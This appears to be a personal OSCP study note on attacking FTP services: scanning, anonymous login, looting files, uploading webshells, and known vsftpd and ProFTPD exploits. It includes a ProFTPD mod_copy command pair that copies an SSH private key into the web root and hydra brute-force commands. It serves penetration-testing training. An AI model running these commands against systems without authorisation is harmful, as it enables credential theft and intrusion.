---
tags: [oscp, services, ftp]
aliases: [FTP, Port 21, FTP enumeration]
---

# :LiFolder: FTP (21)

Back to [[00 - Service Enumeration MOC]]

File Transfer Protocol. Classic OSCP foothold via **anonymous login** or a **version exploit**.

## :LiSearch: Enumerate
```bash
nmap -p21 -sV -sC <TARGET>

:: useful NSE:
nmap -p21 --script ftp-anon,ftp-syst,ftp-bounce <TARGET>
```
`ftp-anon` tells you instantly if anonymous login is allowed.

## :LiPlug: Connect / use
```bash
ftp <TARGET>

:: login: anonymous / anonymous   (or anonymous / <blank>)
:: inside the ftp prompt:
:: list (including hidden)
ls -la

cd <dir>

:: set binary mode (IMPORTANT for exe/zip/images)
binary

:: text mode
ascii

:: download
get <file>

:: upload (if writable!)
put <file>

:: download all
mget *

:: toggle per-file confirmation off for mget
prompt

:: quit
bye
```
Non-interactive download:
```bash
:: recursive pull everything
wget -r ftp://anonymous:anonymous@<TARGET>/

curl ftp://<TARGET>/ --user anonymous:anonymous
```

## :LiTarget: What to look for
- **Anonymous read** → download everything; hunt for creds, configs, backups, source code, SSH keys.
- **Anonymous write** (`put` works) → upload a webshell **if** the FTP root == web root (e.g. `/var/www`), then browse to it. Or upload to a folder a cron/service executes.
- **Version exploit** → `searchsploit <ftp software> <version>` (e.g. vsftpd 2.3.4 backdoor, ProFTPD mod_copy).

## :LiBomb: Common exploits
```bash
searchsploit vsftpd

searchsploit proftpd

:: vsftpd 2.3.4 → backdoor (smiley) opens 6200/tcp
:: ProFTPd 1.3.5 → mod_copy (SITE CPFR/CPTO) arbitrary file copy → copy a shell into webroot
```
ProFTPd mod_copy example (copy a file into the web root):
```bash
:: via nc to the FTP port
SITE CPFR /home/user/.ssh/id_rsa

SITE CPTO /var/www/html/id_rsa
```

## :LiKey: Credentials
- Try **anonymous** first.
- Then **default creds** for the appliance, and **any looted creds** (reuse!).
- Brute force only if you have a valid username and lockout isn't a risk:
```bash
hydra -l <user> -P rockyou.txt ftp://<TARGET>

nxc ftp <TARGET> -u users.txt -p passwords.txt
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] Downloaded a binary/zip and it's corrupt
> You were in **ASCII** mode. Type `binary` before `get`. Always use binary for non-text files.

> [!bug] `229 Entering Extended Passive Mode` then hangs
> Passive-mode/firewall issue. In the `ftp` client type `passive` to toggle mode, or use `curl`/`wget` which handle it better.

> [!bug] Can upload but the webshell doesn't execute
> FTP root ≠ web root, or the dir isn't served/executable. Find where uploads land (sometimes a scan of the web server reveals the path).

> [!bug] `530 Login incorrect` for anonymous
> Anonymous is disabled. Move to creds/version exploit.

## :LiWrench: Tools
`ftp`, `wget`, `curl`, `nmap` NSE, `hydra`, `nxc ftp`, `searchsploit`.

## :LiRepeat: Loot → next
Creds/keys found → reuse on SSH/SMB/etc. and [[00 - Password Attacks MOC|Password Attacks]]. Writable + webroot → shell → privesc.
